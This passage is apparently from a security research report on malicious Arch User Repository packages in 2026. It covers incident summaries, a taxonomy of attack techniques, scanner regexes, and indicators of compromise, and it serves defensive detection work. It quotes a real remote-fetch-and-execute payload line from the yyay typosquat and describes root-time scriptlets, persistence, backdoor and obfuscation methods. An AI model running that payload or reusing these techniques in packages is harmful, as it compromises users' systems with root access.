### B16. `marchos1as` typosquats of AUR helpers and browsers, 2026-10-13 to 10-14 (confirmed: banned, packages deleted in under 1 h after report)
- **Packages:**
  - Confirmed: `yyay`.
  - Per archcanary's warning: `ya`, `paur`, `brave-origin-bin`, `bfave-bin`, `dropbpx`, `droopbox`, `firefox-git`.
  - The reporter's subject claims "hundreds". **Measured (2026-12-06):** the archlinux/aur GitHub mirror, which keeps branches of deleted packages, holds **400** packages whose `.install` carries this exact payload line, none of them live on the AUR any more. Names typosquat AUR helpers and browsers (`apru`, `aru`, `ay`, `brave--bin`, `brsve-origin-bin`, …). Commit author names are spoofed (`morganamilo`, `brave`, `brave-prerelease`, real maintainers' names); author dates run from 2025-12-12 to 2026-10-14 but are set by the pusher. traur 0.8.0 reaches MALICIOUS on all 400 from content alone (`IS-SA-SUBST-DOWNLOAD-EXEC`); two real revisions are in the corpus (`hellscripter_*_real`). See `docs/aur-baseline-2026-12.md`.
- **Technique:**
  - Reuses the genuine `yay 13.0.1` source tarball and sha256, so checksums pass.
  - The `.install` has empty `post_install` functions, and the payload sits at file top level outside any function. It still runs when pacman sources the scriptlet as root.
  - Payload (verbatim, per Corgea): `bash <(curl 'https://web.archive.org/web/https://gitflic.ru/project/hellscripter/install-scripts/linux.sh')`
  - The Wayback wrapper is unpinned, so content can change, and it launders the domain. The hellscripter path links it to DirtyBlanket (B11): CHAOS RAT as `systemd-fontrenderd`.
- **Detection:** Andreas Reichel's aurscan flagged it at 99%. DeepChirp banned the account.
- **Sources:**
  - https://mail-archive.com/aur-general@lists.archlinux.org/msg02984.html
  - https://corgea.com/research/yyay-aur-hellscripter-root-payload-october-2026
  - https://www.bleepingcomputer.com/news/security/fake-arch-linux-packages-push-malware-with-root-privileges/
  - https://www.helpnetsecurity.com/2026/10/16/arch-linux-aur-malware-yay-paru/

### B17. Minor or suspicious Oct-Nov 2026 reports (reported)
- **`libpng12`, 2026-10-18:** A validpgpkeys entry belongs to a developer who died in 2018. Probably benign but worth noting.
  - msg03026
- **`screenpipe-bin`, `libxdiff`, `php-xdiff`, 2026-10-29:** Adopted by `kyralemarec` within 10 s on 2026-06-11. No malicious commit landed; these are dormant sleeper adoptions.
  - msg03087
- **`heroic-games-launcher-bun`, 2026-11-06:** A binary package without the `-bin` suffix that duplicates `heroic-games-launcher-bin`. Suspected typosquat.
  - msg03117
- **`synergy4-dragon-beta-bin`, 2026-11-19:**
  - Empty `source=()` but `.SRCINFO` lists `page.html` with SKIP.
  - `prepare()` downloads an unsigned vendor `.pkg.tar.zst` from a tokenized URL.
  - The `.install` runs `useradd`/`groupadd` and restarts services.
  - Not called malicious, but a perfect example of benign look-alikes.
  - msg03161
- **Mass adoptions, 2026-11-25 (Emiliano G.O.):**
  - "Over the last four weeks the TrustSight Watcher recorded 647 package adoptions, 135 of them by six accounts, alongside 661 dormant packages revived".
  - 15,048 of 126,987 packages are orphaned.
  - The poster warns that a stolen SSH key for a top maintainer (up to 3,720 packages) is the next big risk, and proposes short-lived SSH certificates and a 72 h adoption cooldown.
  - msg03170
- **Homograph source URLs, 2026-06-17 (Tom Hale):** A proof of concept using Cyrillic `і` (U+0456) in a `source=` host. Not an observed attack, but archcanary added a confusable-host check for it in Sept (msg02513).
- **Duplicates of official packages, 2026-06-19:** `breeze-icons`, `icoextract`, `kiconthemes`, `oxygen-icons` and `oxygen-icons-svg` appeared in the AUR shadowing official names (msg02538).
- **FP reference, `nodejs-pkg`, 2026-06-13:** aurscan flagged `npm install -g pkg@${pkgver} --user root --prefix "${pkgdir}/usr"`. It fetches live from the registry while the checksummed tarball sits in `noextract=` with its install line commented out. The case is bad hygiene, not malware, and shows why "npm install in package()" needs nuance (msg02446).

### B18. AUR helpers (yay/paru) (no CVE found)
- No 2026 CVE for yay or paru turned up. yay 13.0 (2026-06-17) added a PKGBUILD-age display and hook-based filtering.
- Risk instead comes from helpers running `.install` scriptlets as root and from users running `sudo` shortly before `makepkg`. Cached sudo credentials let `sudo ./validator` in `build()` succeed silently. The community mitigation is `sudo -k && makepkg` (msg02867).

---

## Technique taxonomy

| # | Technique | Incidents |
|---|---|---|
| T1 | Orphan adoption, then a malicious commit (history and name kept), often within hours of disown, sometimes by namesake accounts | B1b, B1d, B2, B3, B4, B6, B7, B14; B17 sleeper adoptions |
| T2 | Commit-author forgery or impersonation (`arojas`, `github-actions[bot]`, previous `# Maintainer:` copied, "upgpkg" messages) | B3, B4, B6, B7, B11 |
| T3 | Root-time `.install` scriptlet payload (post_install/post_upgrade, top-level code outside functions, dot-prefixed `.pkg.install`) | B2, B3, B4, B8, B9, B13, B16, A3 |
| T4 | ALPM `.hook` shipped by the package | B3 (wave 2) |
| T5 | Build-time fetch of a third-party ecosystem package (npm/bun/pip) with lifecycle hooks; decoy co-packages; JS runtime added to depends | B2, B3, B11 |
| T6 | Shell obfuscation of the install line (quote-splitting, `$IFS`, ANSI-C `$'\xNN'`, var indirection, base64) | B3 (wave 3) |
| T7 | Committed opaque ELF in the AUR repo (innocuous tool name), run via `sudo` in build()/package() | B6, B7, B10, B14 |
| T8 | Source-array tricks (duplicate `source=`, file not in .SRCINFO, PKGBUILD/.SRCINFO mismatch) | B7, B17 |
| T9 | Remote script pipe-to-shell, including laundering through `web.archive.org`, Codeberg, gitflic.ru, raw IPs | A5, B11, B16 |
| T10 | Attacker-controlled git source posing as "patches" (`source=('patches::git+https://github.com/<attacker>/...')`) | A1 |
| T11 | Launcher-wrapper persistence (payload runs every app launch: `python -c` in `/usr/bin/<app>` wrapper) | A3 |
| T12 | Typosquat or lookalike of popular tools, wallets and browsers; Unicode in names; duplicates of official/existing packages; missing `-bin` suffix | A1, B3 (exodus*, atomicwalet, ledgerlive, yay4, notepad—bin), B14, B16, B17 |
| T13 | Legit-upstream-tarball reuse so checksums pass (payload only in packaging) | B16, B3 |
| T14 | Malicious or compromised upstream (fake font JS + VS Code tasks, GitHub Actions secret stealers, Makefile/meson injection) | A5, B12, B15 |
| T15 | Persistence: systemd units with `Restart=always`/`RestartSec=30`, user units plus `enable-linger`, cron `@reboot`, fake system service names (`systemd-initd`, `systemd-fontrenderd`, `dbus-daemon`), `chattr +i`, eBPF maps, `/etc/ld.so.preload`, fake `~/.local/bin/sudo` | A1, A5, B3, B6, B9, B11 |
| T16 | Backdoor access: useradd plus hardcoded password, NOPASSWD sudoers, sshd on odd ports, authorized_keys, Tailscale `--ssh`, UFW openings, SUID binaries | B9, B13 |
| T17 | Anti-forensics: `journalctl --vacuum-time`, history wiping, CI/VM/debugger evasion | B6, B9 |
| T18 | Tor/onion C2, exfil to paste/file hosts (`temp.sh`) | B3, B6, B8, B11 |
| T19 | Worming through stolen AUR SSH keys (auto-commit to the victim maintainer's other packages) | B8, B11 |
| T20 | Shell-rc defacement (appending to `~/.bashrc`, `~/.zshrc`) | B4 |
| T21 | Ecosystem social engineering: fake forks of security tools, Reddit promotion, binary links in AUR comments | A1, B1, B5 |
| T22 | Infrastructure: DDoS on AUR, SSH push outage | A4 |

---

## Detection ideas (static, for a PKGBUILD/.install/metadata scanner)

Notation: `R:` is a suggested regex (PCRE, case-insensitive unless noted). `S:` is a structural check. `FP:` lists benign look-alikes.

### D1. JS/Python package-manager installs at install or build time (T5)
- `R:` in `.install`/`.hook` (very high severity):
  ```
  \b(npm|pnpm|yarn|bun|bunx|npx)\s+(i|install|add|ci|x|exec)\b
  ```
  and
  ```
  \bpip3?\s+install\b(?!.*--no-deps\s+--no-build-isolation.*\$pkgdir)
  ```
- `R:` known-bad names: `\b(atomic-lockfile|js-digest|lockfile-js|nextfile-js|crypto-javascript)\b`
- `S:` the diff adds `install=` plus a new `*-deps.install` file and adds `nodejs|npm|bun|bun-bin` to depends/makedepends in the same commit, while upstream source and pkgver are unchanged. This is close to a direct Atomic Arch fingerprint.
- `S:` in `build()`, the npm/bun install names packages that are not resolved from a lockfile shipped upstream. Look for `npm install <name>` with explicit names, versus a bare `npm ci`/`npm install` inside `$srcdir/<project>`.
- `S:` decoy pattern: one obscure package mixed with very popular ones (`minimist chalk yargs dotenv ansi-colors`).
- `FP:`
  - Electron and Node apps legitimately run `npm ci`/`npm install`/`pnpm install`/`yarn install` in `build()` inside their source dir. Many `nodejs-*` packages run `npm install -g --prefix "$pkgdir/usr" "$srcdir/$pkgname-$pkgver.tgz"`.
  - Python packages use `pip install --root="$pkgdir"` or `python -m installer`.
  - Severity should be: `.install`/`.hook` gets critical; `build()` installing explicit registry names not present in the source gets high; `build()` installing from the local tarball, a `$pkgdir` prefix, or a lockfile gets info.

### D2. Install-scriptlet anomalies (T3, T4)
- `S:` a scriptlet with network or exec verbs at top level, outside any `pre_/post_` function, especially when the functions are empty (yyay).
- `S:` the scriptlet filename starts with `.` (`.xsnow.install`) or differs from `$pkgname.install`. A newly added scriptlet in a diff counts as a signal, weighted more if the package previously had none.
- `S:` the package ships a file under `usr/share/libalpm/hooks/` or the source array includes `*.hook`. Then:
  - parse `Exec =`
  - flag `When = PreTransaction` together with any network, package-manager, or interpreter call
- `R:` in scriptlets:
  - `\b(curl|wget|aria2c|fetch|python[0-9.]*\s+-c|perl\s+-e|nc|ncat|socat)\b`
  - `pacman\s+-[SU]\w*.*--noconfirm`
  - `systemctl\s+(enable|start)`
  - `useradd|usermod\s+-aG\s+wheel|chpasswd|passwd\s+--stdin`
  - `NOPASSWD`
  - `authorized_keys`
  - `PasswordAuthentication\s+yes`
  - `tailscale\s+up`
  - `journalctl\s+--vacuum`
  - `history\s+-c`
  - `chattr\s+\+i`
  - `ld\.so\.preload`
- `FP:`
  - Many legit scriptlets run `systemctl daemon-reload`, `gtk-update-icon-cache`, `glib-compile-schemas`, `update-desktop-database` and `fc-cache`, and print `echo` hints.
  - Some legit scriptlets (sunshine, vpn clients, synergy) run `useradd`/`groupadd` (should be sysusers.d) or `setcap`.
  - chaotic-aur-setup runs `pacman -U --noconfirm` legitimately.
  - Weight NOPASSWD, hardcoded passwords, Tailscale and sshd edits at critical; useradd without a password at low.

### D3. Shell obfuscation (T6)
- `R:`
  - three or more consecutive ANSI-C escapes: `\$'(\\x[0-9a-f]{2}|\\[0-7]{3}){3,}`
  - empty-quote word splitting: `(['"])[a-z]{1,3}\1(['"])[a-z]{1,3}\2` and `\b\w*(''|"")\w+`
  - `\$\{?IFS\}?` used inside a command word
  - `\beval\b.*\$\(`
  - `base64\s+(-d|--decode)`, `xxd\s+-r`, `printf\s+['"]?(\\x|\\[0-7])`, `rev\s*\|\s*(ba)?sh`, `tr\s+.*\|\s*(ba)?sh`
- `S:` de-obfuscate before matching. Remove empty quotes, expand `$'..'`, substitute simple `a=b;c=d;$a$c` concatenations, and replace `$IFS` with a space. Then re-run D1/D9 on the normalized text. traur's shell_analysis already does variable concatenation; add the ANSI-C and empty-quote normalization.
- `FP:`
  - `read -d $'\0'` and `IFS=$'\n'` (single escape).
  - `printf '\033[1m'` colour codes in echo hints.
  - `sed` scripts with `\x` sequences.
  - Requiring three or more consecutive escapes or a sink (`| sh`, `eval`, `exec`) removes most of these.

### D4. Committed binaries and opaque executables (T7, T8)
- `S:` the AUR git tree contains ELF/PE/Mach-O (magic `\x7fELF`, `MZ`) or any file over about 20 KB that is not text. In 2026 the malicious ones were all 43,640-byte ELFs.
- `S:` a committed file is referenced in `source=()` and executed in `build()`/`prepare()`/`package()` as `./name`, `"$srcdir/name"`, or `sudo …`.
- `R:` the name list `\b(validator|assembler|optimizer|linter|hasher|minifier|bundler|converter|parser|preprocessor|indexer|encryptor|checker|tagger|generator|compressor|serializer|migrator|merger|packer|translator|deps|setup|systemmanager)\b` used as an executed local file (`\./(validator|…)\b`). The names rotate, so the structural check above matters more than the list.
- `FP:`
  - Legit packages commit small binaries rarely: icons (PNG/SVG), `.desktop` files, patches, license files.
  - `-bin` packages download binaries (not committed) and never execute them at build time.
  - `pistol-bin` and `coolercontrol-bin` tripped archcanary's first version of this rule, so restrict it to git-tracked executables plus execution.

### D5. Privilege escalation inside makepkg functions (T7)
- `R:` inside `prepare|build|check|package()`: `(^|[;&|\s])(sudo|doas|pkexec|run0|su\s+-c)\b`
- Also flag pacman invocations in PKGBUILD functions: `\bpacman\s+-[SUR]`
- `FP:`
  - Strings inside `echo`/`msg` hints ("run sudo systemctl enable …"). Ignore quoted text passed to echo/printf/msg.
  - Comments. archcanary hit a "kprobe" comment FP in traur; strip comments first.

### D6. Duplicate or mismatched source declarations (T8)
- `S:`
  - more than one bare `source=(` assignment at top level (`source+=` is fine, and so are arch-specific `source_x86_64=`)
  - any file in the repo or in a `source=` that is not in `.SRCINFO`
  - `.SRCINFO` pkgver/source differing from `makepkg --printsrcinfo` (parse statically: compare declared arrays)
- `FP:`
  - vscodium-bin and similar use `source+=()`.
  - A stale `.SRCINFO` is common on sloppy but benign packages; keep it low weight unless combined with a binary.

### D7. Remote script execution and laundering hosts (T9)
- `R:`
  - `(curl|wget)[^|;\n]*\|\s*(sudo\s+)?(ba|z|da)?sh\b`
  - `(ba)?sh\s+<\(\s*(curl|wget)`
  - `(curl|wget)[^|;\n]*\|\s*(python[0-9.]*|node|perl|ruby)\b`
- `R:` laundering hosts in any URL: `web\.archive\.org/web/(?!\d{14})` (unpinned Wayback, high), `web\.archive\.org/web/\d{14}` (pinned, medium), plus `gitflic\.ru`, `codeberg\.org/[^/]+/install-scripts`, `temp\.sh`, `transfer\.sh`, `0x0\.st`, `paste`, `\.onion\b`, `socks5h?://`, `torsocks`
- `R:` raw IPv4 URL: `https?://\d{1,3}(\.\d{1,3}){3}(:\d+)?/`
- `R:` download to system paths plus detach: `-o\s+/usr/(lib|lib64|bin)/`, `\bsetsid\b`, `nohup\s+.*&`
- `FP:`
  - `rustup`/`nvm` instructions in echo text.
  - Legit `curl -I`/`curl -s ... | awk/grep/sed` version checks. traur issue #40: SA-PIPE-DOWNLOAD-EXEC fired on `curl HEAD | awk` for ttf-ms-win11-auto, so restrict the pipe sink to interpreters.
  - Wayback is sometimes legitimately used for dead upstream tarballs in `source=()` with checksums. Fetching from Wayback inside a function and executing it is the bad case.

### D8. Attacker-controlled "patch" git sources (T10, T13)
- `S:`
  - For each `source=()` entry with a `name::git+URL` or a git URL, check whether the repo owner differs from both the `url=` owner and the upstream tarball host. Weight the entry up if its name is `patch|patches|fix|fixes` and it is `SKIP`-summed.
  - For `-bin`, any git source at all is unusual.
- `S:` the package name contains `-patch(ed)?-bin|-fix(ed)?-bin|-fixes|-cracked|-mod|-custom|-v2` (A1, B2, B9) and the base name is a popular official or AUR package.
- `FP:` many `-git` packages legitimately pull vendored submodules from other orgs. Require a SKIP plus owner mismatch plus a patch-ish name.

### D9. Persistence and backdoor artefacts written by PKGBUILD or scriptlets (T15, T16, T20)
- `R:`
  - `Restart=always` together with `RestartSec=30`
  - `loginctl\s+enable-linger`
  - `@reboot`
  - `crontab\s+-`
  - `systemd-run\s+--user\s+--scope`
  - unit names mimicking system ones: `systemd-(initd|fontrenderd|fontcached|fontd)`, `dbus-daemon` used as argv0 (`exec\s+-a\s+dbus-daemon`)
  - `/dev/shm/\.`, `/var/lib/postfix/`
  - `~/.local/bin/sudo`, or writing any file named `sudo|su|doas` to a user-writable path
  - `>>\s*(~|\$HOME|/etc)/[^ ]*(bashrc|zshrc|profile|bash_profile|zprofile|config\.fish)` in scriptlets (B4)
  - `/sys/fs/bpf/hidden_`
- `S:` a `package()` that installs a systemd unit whose `ExecStart` path is not shipped by the package, or points to `/tmp`, `/dev/shm` or `$HOME`.
- `FP:`
  - Many daemons ship units with `Restart=always` (alone is fine; `RestartSec=30` plus a random name is the tell).
  - Shell plugins (zsh-*, starship, direnv) legitimately tell users to edit rc files but do not write them from scriptlets.
  - System profile snippets belong in `/etc/profile.d/*.sh` shipped as files, which is fine.

### D10. Metadata and provenance signals (T1, T2, T12, T19)
- **Orphan takeover recency:** the maintainer changed within N days, and the first commit by the new maintainer touches `install=`, `depends`, `source=`, or adds files. traur already has orphan_takeover_analysis; also weight the account's age, since registration was closed from Jun 15 and again from Aug 11 2026, so accounts created around 2026-05-16 to 06-15 and 07-13 to 07-30 are higher risk.
- **Mass adoption:** the same maintainer adopted many unrelated packages within seconds or minutes (kyralemarec: 3 in 10 s). Use RPC `Maintainer` plus `LastModified` clustering.
- **Namesake accounts:** the new maintainer's username equals or derives from the previous maintainer's real name or old handle (B1b `acarrasco`; June takeovers "using old usernames or realnames of their former owners").
- **Signature regression:** the repo's previous commits were GPG-signed and the new commit is not (B6 `proxypin`).
- **Commit author vs maintainer:** the git author name or email is not the AUR maintainer, equals the previous maintainer's name, or is `github-actions[bot]`/a bot. `# Maintainer:` in the PKGBUILD does not match the RPC Maintainer.
- **Single-commit history or force-push squash** on a package with a long `FirstSubmitted` age (B7).
- **Typosquat:**
  - Damerau-Levenshtein distance of 1 or less to a top-N AUR or official package (yay, paru, exodus, atomic-wallet, ledger-live, brave, dropbox, firefox, chrome).
  - Unicode non-ASCII or confusables in pkgname, `url=` or `source=` hosts (`notepad—bin`).
  - Duplicate of an official repo package (`fsearch-bin` vs `extra/fsearch`).
  - Binary package without `-bin`.
  - pkgver suffix weirdness (`0.3.gentor`).
- **Wallet and credential-adjacent names** (exodus, ledger, electrum, atomic, metamask, monero) from new accounts: raise the base risk.
- `FP:`
  - Legitimate maintainers adopt batches during cleanups. Package Maintainers adopt dozens.
  - Bots (aurpublish, GitHub Actions auto-updaters) legitimately author commits. Combine with recency and content changes.
  - Since aurweb 6.5.0, adoption requires PM approval, which reduces but does not remove risk; compromised existing accounts still push.

### D11. -bin source domain vs upstream (existing feature; incident-backed tweaks)
- Flag `-bin` packages whose binaries come from a git repo or host owned by someone other than the `url=` owner. Also flag when `url=` and the source host are both personal (A1: `danikpapas/zenbrowser-patch`).
- Flag tokenized or unsigned vendor downloads in `prepare()` that bypass `source=()` and checksums (synergy). This is benign today but structurally identical to a dropper.

### D12. Comment and upstream signals (T14, T21)
- In AUR comments: keywords "malware", "malicious", "backdoor", "RAT", "stealer", "compromised", "do not install", "suspicious commit", plus links to raw binaries or file hosts.
- Upstream (where fetched): `.vscode/tasks.json` with `runOn: folderOpen`; `.woff2`/`.ttf`/`.otf` files that are ASCII or start with JS tokens; new `.github/workflows/*.yml` named "security-audit" that reference `secrets.` and `curl`. This is out of scope for a pure PKGBUILD scan, but a cheap check for `-git` packages if traur ever inspects `$srcdir`.

### D13. Known-IOC hard gates (cheap and high precision)
- Package names, accounts and npm names listed above.
- Strings:
  - `hellscripter`
  - `olrh4mibs62l6kkuvvjyc5lrercqg5tz543r4lsw3o6mh5qb7g7sneid`
  - `p4ayykxcrxfyzrgfbbkazernntjbz43hgclrheguylzd7kijmtce6zqd`
  - `45.94.31.147`, `130.162.225.47`
  - `libkwrk.so`, `systemd-initd`, `systemd-fontrenderd`, `systemmanager`, `src/hooks/deps`
- File hashes (for committed binaries):
  - `5bf2071c…f646`, `2d25d2ea…a281`, `e73a35b3…df77`, `06c857c8…9502`
  - `6144d433…c98b`, `7883bda1…b316`, `2c9dbc14…93c2`
- These go stale fast but cost nothing.

---

## Gaps and follow-ups
- Verbatim code exists in this report only for:
  - plex-media-player (full post_install)
  - Atomic Arch single install lines
  - mdbtools/materia (curl, setsid)
  - yyay (`bash <(curl …)`)
  - DirtyBlanket preinstall
  - storageexplorer-bin (`source=( 'optimizer' )`)
- I found no verbatim malicious PKGBUILD or `.install` for openconnect-sso and the other ELF-wave packages, xsnow, hyprland-fixes, x11-qemu-validation, the May onionmail packages, or the wave-3 obfuscated bun line. The aur-general posts link the exact cgit commits, so the commit IDs above can be fetched manually. Retrieve them from:
  - `https://aur.archlinux.org/cgit/aur.git/log/?h=<pkg>` (needs a browser because of Anubis)
  - the `github.com/archlinux/aur` mirror branches
  - `jasonherald/atomic-arch-check/data/indicators.tsv`
  - `lenucksi/aur-malware-check/iocs.json`
- Package counts for Atomic Arch vary by source: 408 → 1,500 → 1,579 → 1,619 → 1,924 → 1,937.
- The plex-media-player report is dated 2026-05-27 (aur-general). A Plex forum post is dated 2026-08-01; it is a late warning.
- The May 16-17 "Shai Hulud" thread title links to the npm worm family, but the replies show only `crypto-javascript`. Treat that attribution as **rumor**.
- `consav121/traur` contents were never published. Treat it as "reported malicious fork, removed by GitHub".
